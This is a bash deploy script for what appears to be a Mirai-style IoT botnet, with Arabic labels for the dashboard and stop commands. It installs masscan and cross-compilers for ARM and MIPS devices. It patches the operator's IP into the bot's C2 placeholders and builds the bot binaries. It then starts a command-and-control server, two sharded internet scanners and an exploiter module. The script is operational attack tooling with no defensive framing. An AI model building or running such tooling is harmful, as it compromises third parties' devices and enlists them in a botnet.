#!/bin/bash
set -e
cd "$(dirname "$0")"
[ -z "$1" ] && { echo "bash deploy.sh <PUB_IP> [API_TOKEN]"; exit 1; }
PUB="$1"; API="${2:-admin-token-changeme}"

apt-get update -qq
apt-get install -y nodejs npm masscan build-essential python3 python3-pip \
  gcc-arm-linux-gnueabi gcc-aarch64-linux-gnu gcc-mips-linux-gnu \
  gcc-mipsel-linux-gnu gcc-mips64-linux-gnuabi64 >/dev/null 2>&1 || true
pip install --quiet aiohttp

sed -i "s/C2_IP_1/$PUB/g; s/C2_IP_2/$PUB/g" bot/bot.c
sed -i "s#http://127.0.0.1:5000#http://$PUB:5000#g" scan/common.py
sed -i "s/PUB_IP || '127.0.0.1'/PUB_IP || '$PUB'/" c2/consts.js || true

mkdir -p c2/payloads
(cd c2 && npm install --silent)
(cd bot && make all 2>&1 | tail -5)

sysctl -w fs.file-max=1048576 >/dev/null 2>&1 || true
ulimit -n 1048576 2>/dev/null || true

(cd c2 && DB=./v4.db API_TOKEN="$API" PUB_IP="$PUB" nohup node server.js > ../c2.log 2>&1 & echo $! > ../c2.pid)
sleep 2
(cd scan && C2="http://127.0.0.1:5000" PUB="http://$PUB:5000" API_TOKEN="$API" SHARD=1/2 \
  nohup python3 -m scan.scanner > ../scan1.log 2>&1 & echo $! > ../scan1.pid)
(cd scan && C2="http://127.0.0.1:5000" PUB="http://$PUB:5000" API_TOKEN="$API" SHARD=2/2 \
  nohup python3 -m scan.scanner > ../scan2.log 2>&1 & echo $! > ../scan2.pid)
(cd scan && C2="http://127.0.0.1:5000" PUB="http://$PUB:5000" API_TOKEN="$API" \
  nohup python3 -m scan.exploiter > ../exp.log 2>&1 & echo $! > ../exp.pid)

echo "اللوحة: http://$PUB:5000  (x-token=$API)"
echo "إيقاف:  bash stop.sh"
